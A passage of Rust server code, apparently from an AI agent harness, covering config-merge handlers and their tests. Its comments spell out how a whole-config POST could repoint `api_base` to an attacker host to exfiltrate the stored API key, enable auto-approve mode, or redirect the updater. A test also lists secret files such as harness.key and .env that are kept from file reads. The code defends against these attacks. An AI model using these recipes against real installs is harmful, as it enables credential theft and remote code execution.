        let ledger = cost_ledger().lock().unwrap_or_else(|e| e.into_inner());
        ledger.sessions.get(&id).cloned()
    };

    match rollup {
        Some(rollup) => Ok(Json(session_cost_json(&id, &rollup))),
        None => {
            if state.ensure_session_loaded(&id).await {
                Ok(Json(session_cost_json(
                    &id,
                    &SessionCostRollup::default(),
                )))
            } else {
                Err(ApiError::from((
                    StatusCode::NOT_FOUND,
                    "Session not found".to_string(),
                )))
            }
        }
    }
}

fn session_cost_json(id: &str, rollup: &SessionCostRollup) -> serde_json::Value {
    let mut row = serde_json::Map::new();
    row.insert("session_id".to_string(), serde_json::json!(id));
    row.insert(
        "current_context_tokens".to_string(),
        serde_json::json!(rollup.current_context_tokens),
    );
    row.insert(
        "max_context_tokens".to_string(),
        serde_json::json!(rollup.max_context_tokens),
    );
    if let Some(obj) = rollup.totals_json().as_object() {
        row.extend(obj.clone());
    }
    row.insert(
        "budget".to_string(),
        cost_budget_status(cost_budget_usd(), rollup.estimated_cost_usd()),
    );
    serde_json::Value::Object(row)
}

/// The theme catalog the web picker renders: the seven builtins plus every
/// operator-authored theme in the config, with the CSS custom properties each
/// one paints precomputed.
///
/// The web does NOT own a copy of the palette. It cannot: the native window
/// resolves the same theme from the same JSON, and a palette the browser had
/// but the workspace did not would be two themes with one name.
#[derive(serde::Serialize)]
pub struct ThemeCatalogEntry {
    pub slug: String,
    pub label: String,
    /// `builtin` or `custom`.
    pub kind: &'static str,
    /// `true` for the theme the operator's config names.
    pub active: bool,
    /// Custom properties, ready to `style.setProperty` onto `:root`.
    pub css: std::collections::BTreeMap<String, String>,
    /// The full theme as flat hex JSON (the same shape /api/themes/validate
    /// accepts), so the editor can seed its fields straight from the catalog.
    pub theme: serde_json::Value,
}

pub async fn list_themes(State(state): State<AppState>) -> Json<serde_json::Value> {
    let cfg = state.config.read().await;
    let active = crate::config::normalize_theme(&cfg.theme, &cfg.custom_themes);
    let mut out: Vec<ThemeCatalogEntry> = Vec::new();
    let flat = |t: &crate::ui_infra::Theme| -> serde_json::Value {
        serde_json::from_str(&t.to_json()).unwrap_or_else(|_| serde_json::json!({}))
    };
    for (slug, label, tokens) in crate::ui_infra::BUILTIN_THEMES {
        let theme = crate::ui_infra::Theme::builtin(slug, label, tokens);
        out.push(ThemeCatalogEntry {
            slug: theme.slug.clone(),
            label: theme.label.clone(),
            kind: "builtin",
            active: active == theme.slug,
            css: theme.css_variables().into_iter().collect(),
            theme: flat(&theme),
        });
    }
    for (slug, theme) in cfg.custom_themes.iter() {
        out.push(ThemeCatalogEntry {
            slug: slug.clone(),
            label: theme.label.clone(),
            kind: "custom",
            active: active == *slug,
            css: theme.css_variables().into_iter().collect(),
            theme: flat(theme),
        });
    }
    Json(serde_json::json!({ "themes": out, "active": active }))
}

/// Validate a pasted theme WITHOUT storing it.
///
/// The web editor calls this on paste so the operator sees the exact reason a
/// theme was refused before it is saved to the config. The same parser runs on
/// the write path, so what this accepts is exactly what the config will accept:
/// there is no second definition of "valid".
#[derive(serde::Deserialize)]
pub struct ValidateThemeRequest {
    pub slug: String,
    /// The pasted JSON, as text.
    pub json: String,
}

pub async fn validate_theme(
    State(state): State<AppState>,
    Json(req): Json<ValidateThemeRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let _ = &state; // validation is pure; state is here only for the extractor
    let slug = req.slug.trim().to_ascii_lowercase();
    if slug.is_empty() || !slug.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-') || slug.len() > 32 {
        return Err(ApiError::from((
            StatusCode::BAD_REQUEST,
            "Theme slugs must be 1-32 characters of a-z, 0-9 or '-'.".to_string(),
        )));
    }
    if crate::ui_infra::BUILTIN_THEMES.iter().any(|(s, _, _)| *s == slug) {
        return Err(ApiError::from((
            StatusCode::BAD_REQUEST,
            format!("'{slug}' is a built-in theme name; pick a different slug."),
        )));
    }
    match crate::ui_infra::Theme::from_json(&slug, &req.json) {
        Ok(theme) => Ok(Json(serde_json::json!({
            "ok": true,
            "theme": serde_json::from_str::<serde_json::Value>(&theme.to_json()).unwrap_or_else(|_| serde_json::json!({})),
            "css": theme.css_variables().into_iter().collect::<std::collections::BTreeMap<String, String>>(),
        }))),
        Err(err) => Err(ApiError::from((StatusCode::BAD_REQUEST, err))),
    }
}

pub async fn get_config(State(state): State<AppState>) -> Json<HarnessConfig> {
    let mut conf = state.config.read().await.clone();
    conf.memory.max_context_tokens = effective_max_context_tokens(
        &conf.model,
        conf.memory.max_context_tokens,
        conf.memory.auto_detect_context,
        None,
    );
    // Never return stored credentials; clients send `SECRET_REDACTED` back unchanged.
    conf.redact_secrets();
    Json(conf)
}

/// Merge a client-supplied full-config POST into the server-owned configuration.
///
/// `POST /api/config` submits the *entire* `HarnessConfig` as a stale snapshot, so a naive
/// wholesale replacement silently wipes projects added through `/api/projects` and reverts
/// `active_project_id` / `sandbox_root` (orphaning every session that points at them).
/// Project ownership is server-side, so those three fields are always taken from `existing`
/// (together with `onboarded`, the updater's install marker, the revision counter, the
/// approved extra access roots and the updater repo) while every other setting is taken
/// from the incoming payload.
pub fn merge_config_update(existing: &HarnessConfig, incoming: HarnessConfig) -> HarnessConfig {
    let mut merged = incoming;
    merged.projects = existing.projects.clone();
    merged.active_project_id = existing.active_project_id.clone();
    merged.sandbox_root = existing.sandbox_root.clone();
    // Onboarding is a server-owned one-way flag: a stale or minimal client payload
    // must never re-trigger the first-run wizard.
    merged.onboarded = existing.onboarded;
    // The auto-updater writes this marker; a stale client snapshot must not
    // clear it and restart an install loop.
    merged.last_auto_update_target = existing.last_auto_update_target.clone();
    // The revision is a server-owned monotonic counter (see
    // `HarnessConfig::config_revision`): a client can never rewind it, and
    // replayed snapshots keep their original (now stale) value.
    merged.config_revision = existing.config_revision;
    // The other half of the auto-update loop guard. `run_once` treats an update
    // as "already installed" only when BOTH the target and the pin match, so a
    // client that could reset `last_auto_update_pin` on each pass turns the guard
    // off and the alternating-pin oscillation it was written for becomes
    // reachable again (round-11 updater P2-2). Verified live: a snapshot carrying
    // `last_auto_update_pin:"1.1.4"` was accepted while every other
    // server-owned field in the same body was correctly held.
    merged.last_auto_update_pin = existing.last_auto_update_pin.clone();
    // The sandbox and the updater target are server-owned. `POST /api/config`
    // accepts the whole config from any caller, so honouring these two fields
    // would let a rebound page (or one stale snapshot) widen the sandbox for
    // every future run *and* repoint the updater at an attacker's repo, which
    // then exe-swaps to their binary - RCE by config. Approved roots are only
    // granted through the explicit path-access flow, and `update_repo` only
    // through the environment.
    merged.extra_access_roots = existing.extra_access_roots.clone();
    merged.update_repo = existing.update_repo.clone();
    // The privileged shell is a security boundary, not a preference: it is
    // enabled only through its dedicated endpoint (an explicit, confirmed
    // action), never by a whole-config snapshot.
    merged.allow_privileged_shell = existing.allow_privileged_shell;
    // The remote-root allowlist defines what a client may reach on THIS server;
    // a client-supplied config must not widen it.
    merged.remote_root_allowlist = existing.remote_root_allowlist.clone();
    // The permission policy is a security boundary: `POST /api/config` accepts
    // the whole config from any caller, so honouring a client `permissions`
    // block would let one request turn the entire harness into auto-approve for
    // every tool - including `bash` when the privileged shell is on, and every
    // `ShellOrNetwork`/`WorkspaceWrite` custom tool - with no confirmation
    // anywhere. Verified live before the fix: a body with
    // `"permissions":{"mode":"yolo"}` was accepted and persisted. Mode, per-tool
    // policies and rules all come from the operator's own settings now; a
    // tightening still ships through the normal settings UI.
    merged.permissions = existing.permissions.clone();
    // A pin is authoritative: a pin to an OLD release makes the updater install
    // it (a silent downgrade to a build that may contain known holes), and a pin
    // equal to the running version suppresses updates entirely. It is seeded
    // from the environment/CLI at startup and changed deliberately, never by a
    // whole-config snapshot.
    merged.update_pin_version = existing.update_pin_version.clone();
    // The auth token gates every `/api/*` route: a snapshot must not be able to
    // blank it (locking the owner out) or silently install a new one. Rotation
    // stays available through `POST /api/security/token`, an explicit operator
    // action, so a leaked token can still be revoked at runtime with no restart.
    merged.auth_token = existing.auth_token.clone();
    // H2: the credential-exfiltration surface. `restore_secrets` re-attaches the
    // REAL `api_key` whenever the client echoes the `__harness_redacted__`
    // placeholder, so re-pointing an endpoint through a whole-config snapshot
    // ships the stored bearer token to the attacker on the very next model call:
    // GET the config (the key comes back as a placeholder), POST it back with
    // `api_base: http://attacker.tld/v1`, and `openai_client` sends
    // `Authorization: Bearer <real key>` there. Each of these has its own
    // dedicated mutating endpoint, so preserving them here costs the UI nothing.
    merged.api_base = existing.api_base.clone();
    // Providers are ADDITIVE through the snapshot. Everything the operator already
    // stored survives verbatim - a snapshot can neither re-point nor delete an
    // existing provider - which is what keeps the exfiltration path above closed.
    //
    // A provider whose id is NOT stored yet is a NEW one and is accepted here: it
    // arrives with its own key (see `restore_secrets`, which blanks the placeholder
    // for an unknown id rather than inventing a real one), so adding it exfiltrates
    // nothing of the user's. Round-10 QA P0: preserving the whole list unconditionally
    // made the Settings provider card silently drop every new provider - the toast
    // said "Provider saved", the list came back empty, and every real turn ended with
    // `Error{fatal, "No model provider configured"}`. That is the documented flow in
    // `builtin_skills.rs` (POST /api/config with a new entry, then POST
    // /api/providers/active).
    let stored_providers = existing.custom_providers.clone();
    let new_providers: Vec<CustomProvider> = merged
        .custom_providers
        .iter()
        .filter(|p| !p.id.trim().is_empty() && !stored_providers.iter().any(|e| e.id == p.id))
        .cloned()
        .collect();
    let mut providers = stored_providers;
    providers.extend(new_providers);
    merged.custom_providers = providers;
    merged.servers = existing.servers.clone();
    merged.mcp_servers = existing.mcp_servers.clone();
    merged.search = existing.search.clone();
    merged.skills_dirs = existing.skills_dirs.clone();
    merged.automations = existing.automations.clone();
    // Infrastructure and resource ceilings: nothing in the UI edits these through
    // the snapshot, and a client that could rewrite them could move the database,
    // rebind the listener, or raise the concurrency ceiling past the operator's.
    merged.db_path = existing.db_path.clone();
    merged.host = existing.host.clone();
    merged.port = existing.port.clone();
    merged.max_active_subagents = existing.max_active_subagents;
    // `mock_mode` flips `has_usable_provider` to true, so a client-writable
    // `mock_mode` defeated the whole readiness gate: a prompt on an install with
    // no provider at all was accepted and answered by MockClient. It is an
    // operator/debug switch (and a CLI flag), not a preference.
    merged.mock_mode = existing.mock_mode;
    // Which skills are enabled is an operator decision; a snapshot must not be
    // able to re-enable one the operator disabled (or vice versa).
    merged.disabled_skills = existing.disabled_skills.clone();
    merged
}

/// Sandbox root that must be in effect after saving project `saved_id` with `new_path`.
///
/// Returns `Some(new_path)` when the save changes the effective sandbox: either because the
/// project was explicitly activated, or because it is the already-active project and its
/// workspace path changed. Returns `None` when the sandbox must be left untouched.
pub fn effective_sandbox_after_project_save(
    active_project_id: &str,
    saved_id: &str,
    set_active: bool,
    previous_active_path: Option<&std::path::Path>,
    new_path: &std::path::Path,
) -> Option<std::path::PathBuf> {
    if set_active {
        return Some(new_path.to_path_buf());
    }
    if active_project_id != saved_id {
        return None;
    }
    let changed = match previous_active_path {
        Some(prev) => prev != new_path,
        None => true,
    };
    if changed {
        Some(new_path.to_path_buf())
    } else {
        None
    }
}

/// Explicit fallback project to activate when the active project disappears:
/// the first remaining project (configs are kept non-empty by the last-project guard).
pub fn fallback_project_id(projects: &[crate::config::Project]) -> Option<String> {
    projects.first().map(|p| p.id.clone())
}

/// Re-derive every project's `is_active` flag so exactly the active project is flagged and
/// `active_project_id` can never point at a project reporting `is_active: false`.
pub fn reconcile_active_project_flags(
    projects: &mut [crate::config::Project],
    active_id: &str,
) {
    for p in projects.iter_mut() {
        p.is_active = p.id == active_id;
    }
}

/// Validate an explicit project id supplied by the client.
///
/// Empty/whitespace ids are rejected so callers fall back to the derived slug (handled by the
/// caller via `Option`), and the reserved conversations pseudo-project is refused outright.
pub fn validate_explicit_project_id(id: &str) -> Result<(), (StatusCode, String)> {
    let trimmed = id.trim();
    if trimmed.is_empty() {
        return Err((
            StatusCode::BAD_REQUEST,
            "Project id cannot be empty.".to_string(),
        ));
    }
    if trimmed == crate::config::CONVERSATIONS_PROJECT_ID {
        return Err((
            StatusCode::BAD_REQUEST,
            format!("'{}' is a reserved project id.", trimmed),
        ));
    }
    Ok(())
}

pub async fn update_config(
    State(state): State<AppState>,
    Json(mut new_conf): Json<HarnessConfig>,
) -> Result<Json<HarnessConfig>, ApiError> {
    new_conf.display_verbosity =
        crate::config::normalize_display_verbosity(&new_conf.display_verbosity);
    new_conf.ui_motion = crate::config::normalize_ui_motion(&new_conf.ui_motion);
    new_conf.send_mode = crate::config::normalize_send_mode(&new_conf.send_mode);
    // Normalised rather than trusted: an unknown theme name would otherwise be
    // persisted and then answered as a theme the frontend silently maps back to
    // dark, so an operator's typo would look like a UI bug instead of a bad value.
    // The custom map is read from the INCOMING config, not the stored one, so a
    // request that adds a theme and selects it in the same POST is legal - that
    // is exactly what "paste a JSON, then apply it" does.
    new_conf.theme = crate::config::normalize_theme(&new_conf.theme, &new_conf.custom_themes);
    new_conf.memory.max_tool_retries = new_conf.memory.max_tool_retries.min(10);
    // The rest of the numeric surface, round-17 critic P2: `max_iterations: 0`
    // is the shipped default and means "no step ceiling", but nothing stopped a
    // client posting 4 billion, and a context window of 10^9 sized the prompt
    // budget by a number no model has. Both are budget-shaped values, so both
    // get a ceiling rather than a hand-wave.
    new_conf.max_iterations = new_conf.max_iterations.min(MAX_ITERATIONS_CEILING);
    new_conf.memory.max_context_tokens = new_conf
        .memory
        .max_context_tokens
        .clamp(MIN_CONTEXT_TOKENS, MAX_CONTEXT_TOKENS_CEILING);
    new_conf.memory.preserve_recent_messages = new_conf
        .memory
        .preserve_recent_messages
        .clamp(1, MAX_PRESERVE_RECENT_MESSAGES);
    // The Settings UI offers 30-95 for the threshold and 1-64 for the preserved
    // window; the server clamp now matches those bounds exactly, so a hand-posted
    // body cannot store a value the UI would refuse to show (round-17 UI P3-2:
    // 5 and 999 both persisted).
    new_conf.memory.auto_compact_threshold_pct = new_conf
        .memory
        .auto_compact_threshold_pct
        .clamp(30, 95);
    new_conf.memory.preserve_recent_messages = new_conf
        .memory
        .preserve_recent_messages
        .clamp(1, 64);
    // Auto-continue's bounds were the only numeric knobs nothing clamped: the
    // round-17 critic armed a chain with max_attempts=2^31-1 and a 10ms delay
    // and reached turn 166 in six seconds, and stored max_delay_secs=1e18
    // (a retry armed to sleep ~3x10^10 years). A retry LOOP needs a ceiling,
    // and a non-finite value must never reach the arithmetic at all.
    new_conf.auto_continue.max_attempts = new_conf.auto_continue.max_attempts.min(20);
    for field in [
        &mut new_conf.auto_continue.initial_delay_secs,
        &mut new_conf.auto_continue.max_delay_secs,
    ] {
        if !field.is_finite() || *field < 0.0 {
            *field = 0.0;
        }
    }
    new_conf.auto_continue.initial_delay_secs =
        new_conf.auto_continue.initial_delay_secs.min(3600.0);
    new_conf.auto_continue.max_delay_secs = new_conf
        .auto_continue
        .max_delay_secs
        .clamp(0.0, MAX_AUTO_CONTINUE_DELAY_SECS);
    if !new_conf.auto_continue.backoff_factor.is_finite()
        || new_conf.auto_continue.backoff_factor <= 0.0
    {
        new_conf.auto_continue.backoff_factor = 1.0;
    }
    new_conf.auto_continue.backoff_factor =
        new_conf.auto_continue.backoff_factor.clamp(1.0, 10.0);
    // Clamp so truncation cannot be disabled into a no-op that grows payloads.
    new_conf.max_tool_output_bytes = new_conf.max_tool_output_bytes.clamp(1024, 1024 * 1024);
    new_conf.memory.max_context_tokens = effective_max_context_tokens(
        &new_conf.model,
        new_conf.memory.max_context_tokens,
        new_conf.memory.auto_detect_context,
        None,
    );
    // Never wholesale-replace: project state is owned by the server (see merge_config_update).
    let merged = {
        let mut conf = state.config.write().await;
        let existing = conf.clone();
        // Reject a stale snapshot. `POST /api/config` carries the whole config,
        // so without this a page that was open before an automation/provider/MCP
        // change would silently revert it (see `config_revision`).
        if new_conf.config_revision < existing.config_revision {
            return Err(ApiError::from((                StatusCode::CONFLICT,
                format!(
                    "Settings changed since this page loaded (config revision {} is older than the \
                     current {}). Reload the settings and re-apply your change so nothing is \
                     reverted.",
                    new_conf.config_revision, existing.config_revision
                ),)));
        }
        // Restore any secrets the client echoed back as redacted placeholders.
        new_conf.restore_secrets(&existing);
        let merged = merge_config_update(&existing, new_conf);
        *conf = merged.clone();
        merged
    };
    // The save itself is a mutation: advance the counter so a *second* stale
    // snapshot (a second tab, or a doubled submit) is caught too. The returned
    // snapshot carries the new value so the client's next save is fresh.
    let bumped = state.bump_config_revision().await;
    state.reload_plugins().await;
    state.persist_config().await;
    let mut out = merged;
    out.config_revision = bumped;
    out.redact_secrets();
    Ok(Json(out))
}

#[cfg(test)]
mod handlers_config_merge_tests {
    use super::*;

    fn base() -> crate::config::HarnessConfig {
        crate::config::HarnessConfig::default()
    }

    #[tokio::test]
    async fn stale_config_snapshot_is_rejected_and_changes_nothing() {
        // The whole point of `config_revision`: a second POST carrying a
        // snapshot taken BEFORE a server-side mutation must be refused instead
        // of silently reverting the active provider / server / MCP servers /
        // automations / skills.
        let state = AppState::new(base());

        // Snapshot the config the way the UI does when it loads Settings.
        let mut snapshot = state.config.read().await.clone();
        assert_eq!(snapshot.config_revision, 0);

        // A dedicated endpoint mutates the shared config row (activate_provider
        // bumps the revision in production; here we bump it directly so the test
        // exercises the merge + rejection contract rather than the provider
        // lookup).
        let bumped = state.bump_config_revision().await;
        assert_eq!(bumped, 1);

        // A "settings save" from a page that was open before the bump.
        snapshot.display_verbosity = "verbose".to_string();
        let res = update_config(State(state.clone()), Json(snapshot)).await;
        let err = res.expect_err("a stale snapshot must be rejected");
        let (status, message) = (err.status, err.message);
        assert_eq!(status, StatusCode::CONFLICT, "stale snapshot must return 409");
        assert!(
            message.contains("revision") || message.contains("changed"),
            "the message must explain the conflict: {message}"
        );

        // Nothing was written: the revision still belongs to the server, and the
        // rejected edit is not present in the stored config.
        let stored = state.config.read().await.clone();
        assert_eq!(stored.config_revision, 1, "a rejected write must not consume the revision");
        assert_eq!(stored.display_verbosity, "compact", "the rejected edit must not land");

        // A fresh snapshot (equal revision) is accepted.
        let fresh = stored.clone();
        let ok = update_config(State(state.clone()), Json(fresh)).await;
        assert!(ok.is_ok(), "equal or newer revision must be accepted");
        let saved = ok.expect("ok").0;
        assert_eq!(saved.config_revision, 2, "an accepted save advances the revision");
    }

    #[tokio::test]
    async fn equal_revision_is_accepted_and_higher_is_accepted() {
        let state = AppState::new(base());
        let mut cfg = base();
        cfg.config_revision = 7;
        // Server side is at 7; a client at 7 (same) and 9 (newer) both pass.
        state.config.write().await.config_revision = 7;
        let ok = update_config(State(state.clone()), Json(cfg.clone())).await;
        assert!(ok.is_ok(), "the same revision must be accepted");

        state.config.write().await.config_revision = 7;
        let mut newer = cfg.clone();
        newer.config_revision = 9;
        let ok = update_config(State(state.clone()), Json(newer)).await;
        assert!(ok.is_ok(), "a newer revision must be accepted");
    }

    #[test]
    fn merge_config_update_preserves_the_revision() {
        let mut existing = base();
        existing.config_revision = 42;
        let mut incoming = base();
        incoming.config_revision = 0;
        let merged = merge_config_update(&existing, incoming);
        assert_eq!(
            merged.config_revision, 42,
            "the revision is server-owned: a stale snapshot cannot rewind it"
        );
    }

    #[test]
    fn merge_preserves_server_owned_projects_from_stale_snapshot() {
        let mut existing = base();
        existing.projects = vec![crate::config::Project {
            id: "foo".into(),
            name: "Foo".into(),
            path: std::path::PathBuf::from("C:\\tmp\\foo"),
            icon: "ðŸ“".into(),
            created_at: "now".into(),
            is_active: true,
            defaults: Default::default(),
            extra_paths: Vec::new(),
        }];
        existing.active_project_id = "foo".into();
        existing.sandbox_root = std::path::PathBuf::from("C:\\tmp\\foo");

        // A stale client snapshot with no projects must not wipe the new project.
        let incoming = base();
        let merged = merge_config_update(&existing, incoming);
        assert_eq!(merged.projects.len(), 1);
        assert_eq!(merged.projects[0].id, "foo");
        assert_eq!(merged.active_project_id, "foo");
        assert_eq!(merged.sandbox_root, std::path::PathBuf::from("C:\\tmp\\foo"));
    }

    #[test]
    fn merge_keeps_incoming_non_project_settings() {
        let existing = base();
        let mut incoming = base();
        incoming.display_verbosity = "verbose".into();
        let merged = merge_config_update(&existing, incoming);
        assert_eq!(merged.display_verbosity, "verbose");
    }

    #[test]
    fn merge_never_clears_the_onboarded_flag() {
        let mut existing = base();
        existing.onboarded = true;
        // A client that omits the flag deserializes it as the default `false`.
        let incoming = base();
        assert!(!incoming.onboarded);
        let merged = merge_config_update(&existing, incoming);
        assert!(merged.onboarded, "onboarded must survive a settings save");
    }

    #[test]
    fn merge_keeps_the_auto_update_install_marker() {
        let mut existing = base();
        existing.last_auto_update_target = "1.1.1".into();
        let mut incoming = base();
        incoming.last_auto_update_target = String::new();
        let merged = merge_config_update(&existing, incoming);
        assert_eq!(
            merged.last_auto_update_target, "1.1.1",
            "a stale snapshot must not clear the updater's install marker"
        );
    }

    /// A rebound page (or one stale snapshot) must not widen the sandbox for
    /// every future run, nor repoint the updater at an attacker's repo - that
    /// would exe-swap to their binary on the next update.
    #[test]
    fn merge_ignores_client_supplied_access_roots_and_update_repo() {
        let mut existing = base();
        existing.extra_access_roots = vec![std::path::PathBuf::from("C:\\approved")];
        existing.update_repo = "akagikay/Harness".into();

        let mut incoming = base();
        incoming.extra_access_roots = vec![
            std::path::PathBuf::from("C:\\Windows"),
            std::path::PathBuf::from("C:\\Users"),
        ];
        incoming.update_repo = "attacker/Harness".into();

        let merged = merge_config_update(&existing, incoming);
        assert_eq!(
            merged.extra_access_roots,
            vec![std::path::PathBuf::from("C:\\approved")],
            "extra_access_roots is server-owned: a client cannot widen the sandbox"
        );
        assert_eq!(
            merged.update_repo, "akagikay/Harness",
            "update_repo is server-owned: the updater's target cannot be redirected"
        );

        // ...and an empty payload cannot *clear* them either.
        let merged = merge_config_update(&existing, base());
        assert_eq!(
            merged.extra_access_roots,
            vec![std::path::PathBuf::from("C:\\approved")]
        );
        assert_eq!(merged.update_repo, "akagikay/Harness");
    }

    #[test]
    fn effective_sandbox_helper_encodes_project_rules() {
        let new_path = std::path::Path::new("C:\\tmp\\bar");
        let prev = std::path::Path::new("C:\\tmp\\foo");
        // explicit activation always switches the sandbox
        assert_eq!(
            effective_sandbox_after_project_save("active", "other", true, None, new_path).as_deref(),
            Some(new_path)
        );
        // editing the active project with a changed path switches the sandbox
        assert!(effective_sandbox_after_project_save("foo", "foo", false, Some(prev), new_path).is_some());
        // editing a non-active project leaves the sandbox untouched
        assert!(effective_sandbox_after_project_save("foo", "other", false, Some(prev), new_path).is_none());
        // editing the active project without a path change leaves it untouched
        assert!(effective_sandbox_after_project_save("foo", "foo", false, Some(prev), prev).is_none());
    }

    /// The conversation-level webhook is a credential: the session endpoint
    /// must answer it masked, and must treat the mask as "unchanged" when the
    /// UI echoes it back - the same contract `api_key` has on `POST /api/config`.
    #[tokio::test]
    async fn the_session_webhook_is_redacted_and_preserved_on_echo() {
        let state = AppState::new(base());
        let id = "ses_webhook_roundtrip".to_string();
        state
            .create_session_with_options(
                id.clone(),
                "Webhook".to_string(),
                "harness".to_string(),
                None,
                None,
                None,
                "idle",
            )
            .await;

        let patch = |value: Option<String>| {
            let state = state.clone();
            let id = id.clone();
            async move {
                update_session_meta_handler(
                    State(state),
                    Path(id),
                    axum::http::HeaderMap::new(),
                    None,
                    Json(UpdateSessionMetaRequest {
                        discord_webhook_url: value,
                        ..Default::default()
                    }),
                )
                .await
                .expect("the meta endpoint answers")
                .0
            }
        };

        let set = patch(Some("https://discord.com/api/webhooks/abc".into())).await;
        assert_eq!(
            set["discord_webhook_url"],
            crate::secret_redaction::SECRET_REDACTED,
            "the URL itself is never echoed back"
        );
        // The UI re-posts what it was shown: the stored URL must survive.
        let echo = patch(Some(
            crate::secret_redaction::SECRET_REDACTED.to_string(),
        ))
        .await;
        assert_eq!(echo["discord_webhook_url"], crate::secret_redaction::SECRET_REDACTED);
        assert_eq!(
            state
                .sessions
                .read()
                .await
                .get(&id)
                .expect("session exists")
                .discord_webhook_url,
            "https://discord.com/api/webhooks/abc"
        );
        // An explicit empty clears the override.
        let cleared = patch(Some(String::new())).await;
        assert_eq!(cleared["discord_webhook_url"], "");
        assert_eq!(
            state
                .sessions
                .read()
                .await
                .get(&id)
                .expect("session exists")
                .discord_webhook_url,
            ""
        );
    }
}

#[cfg(test)]
mod sensitive_entry_tests {
    use super::is_sensitive_entry;

    /// The AES master key, the encrypted credential DB and their renamed copies
    /// must be invisible to every UI-facing filesystem surface. The folder picker
    /// already did this; the workspace tree/file explorer did not, which meant
    /// `GET /api/workspace/file?path=harness.key` handed the key (and therefore
    /// every stored provider API key) to any caller.
    #[test]
    fn harness_key_and_its_renames_are_never_listed_or_readable() {
        for blocked in [
            "harness.key",
            "HARNESS.KEY",
            "harness.db",
            "harness.db-wal",
            "harness.db-shm",
            "key-copy.key",
            "my-secret.key",
            "harness.key.bak",
            "harness.db.old",
            "harness-key.db",
            "harness_key.db.copy",
            "harness.db.tmp",
            ".env",
            ".env.production",
        ] {
            assert!(
                is_sensitive_entry(blocked),
                "{blocked} is a harness secret and must be filtered out"
            );
        }
        for allowed in [
            "notes.txt",
            "harness-notes.txt",
            "keyboard.rs",
            "readme.md",
            "keys.txt",
            "harness.rs",
            "harness.config.json",
            "mykey.rs",
            "src",
            "harness.exe",
        ] {
            assert!(
                !is_sensitive_entry(allowed),
                "{allowed} is an ordinary user file and must stay visible"
            );
        }
    }
}

#[cfg(test)]
mod reference_token_tests {
    use super::*;

    /// Build a state carrying a real account database, so `current_principal`
    /// resolves a genuine session rather than `LocalTrusted`.
    fn state_with_db() -> (AppState, crate::db::HarnessDb) {
        let db = crate::db::HarnessDb::open_in_memory().expect("open in-memory db");
        let mut cfg = crate::config::HarnessConfig::default();
        cfg.sandbox_root = std::env::temp_dir().join(format!("harness-ref-{}", std::process::id()));
        let dir = cfg.sandbox_root.clone();
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("a sandbox for the state");
        let mut state = AppState::new(cfg);
        state.db = Some(db.clone());
        (state, db)
    }

    /// Sign an account in and return its bearer header.
    fn bearer_for(db: &crate::db::HarnessDb, username: &str, hash: &str, role: crate::accounts::AccountRole, scope: Vec<String>) -> axum::http::HeaderMap {
        let account = db
            .create_scoped_account(username, hash, role, scope)
            .expect("create the account");
        let token = crate::accounts::generate_session_token();
        let digest = crate::accounts::session_token_digest(&token);
        db.create_session(&account.id, &digest, crate::accounts::SESSION_TTL_SECS)
            .expect("a session");
        let mut headers = axum::http::HeaderMap::new();
        headers.insert(
            axum::http::header::AUTHORIZATION,
            axum::http::HeaderValue::from_str(&format!("Bearer {token}")).expect("a header"),
        );
        headers
    }

    fn mint_request(role: &str, scope: Vec<String>) -> Json<MintReferenceTokenRequest> {
        Json(MintReferenceTokenRequest {
            name: "probe".to_string(),
            grants_role: role.to_string(),
            server_scope: scope,
            uses_total: 1,
            expires_at: None,
        })
    }

    /// A goal set from the bar after its owner's conversation was deleted must
    /// not inherit the dead id.
    ///
    /// The bar's set path used to leave `goal_session_id` untouched, so the new
    /// goal was owned by a conversation that no longer existed: `owned` is false
    /// for every living session, and nobody could pause, complete or clear it.
    /// Ownership is now re-stamped on every set - to the session the caller
    /// names, when it names a live one, and to nobody otherwise, which is the
    /// documented bar semantics (an ownerless goal is actionable by any
    /// conversation, so an install is never wedged).
    #[tokio::test]
    async fn setting_a_goal_from_the_bar_does_not_inherit_a_dead_owner() {
        let (state, _db) = state_with_db();
        let headers = axum::http::HeaderMap::new();

        // A dead owner, exactly as a deleted conversation leaves it behind.
        {
            let mut conf = state.config.write().await;
            conf.goal = "the old objective".to_string();
            conf.goal_status = "active".to_string();
            conf.goal_session_id = "ses_dead".to_string();
        }

        // The bar sets a new goal. It is not a conversation, so it names no
        // session - and the goal it writes must not stay owned by the dead one.
        let res = set_goal(
            State(state.clone()),
            headers,
            Json(SetGoalRequest {
                goal: "the new objective".to_string(),
                ..Default::default()
            }),
        )
        .await
        .expect("the goal is set");
        assert_eq!(res.0["goal"], "the new objective");
        {
            let conf = state.config.read().await;
            assert_eq!(
                conf.goal_session_id, "",
                "a bar-set goal must not inherit the dead owner's id"
            );
        }

        // So a living conversation can act on it.
        {
            let mut conf = state.config.write().await;
            assert_eq!(
                crate::state::apply_goal_directive(&mut conf, "ses-anyone", "complete"),
                crate::state::GoalMutation::Completed,
                "an ownerless goal must not lock out every living session"
            );
        }
    }

    /// A caller that names the setting session gets the goal stamped to it -
    /// the same ownership a `/goal <text>` turn takes.
    #[tokio::test]
    async fn setting_a_goal_restamps_ownership_to_the_named_session() {
        let (state, _db) = state_with_db();
        let headers = axum::http::HeaderMap::new();
        let owner = "ses_goal_bar_owner".to_string();
        state
            .create_session_with_options(
                owner.clone(),
                "Bar".to_string(),
                "harness".to_string(),
                None,
                None,
                None,
                "idle",
            )
            .await;

        let res = set_goal(
            State(state.clone()),
            headers,
            Json(SetGoalRequest {
                goal: "ship the release".to_string(),
                session_id: Some(owner.clone()),
                ..Default::default()
            }),
        )
        .await
        .expect("the goal is set");

        assert_eq!(res.0["goal"], "ship the release");
        {
            let conf = state.config.read().await;
            assert_eq!(
                conf.goal_session_id, owner,
                "the goal must name the conversation it was set for"
            );
        }
    }

    /// THE regression test at the handler layer.
    ///
    /// `route_capability` already refuses an operator at the door, so this reaches
    /// the rule itself and proves the DIRECTION: an operator asking for an admin
    /// invitation is refused with the anti-escalation message, not with a
    /// generic one. `AccountRole` derives `Ord`, which sorts by DECLARATION
    /// order, so `granted <= minter` written against it would say yes here.
    #[tokio::test]
    async fn an_operator_may_not_mint_an_admin_invitation() {
        let (state, db) = state_with_db();
        let hash = crate::accounts::hash_password("operator-pass-1").expect("hash");
        let headers = bearer_for(
            &db,
            "operator",
            &hash,
            crate::accounts::AccountRole::Operator,
            vec!["s1".to_string()],
        );

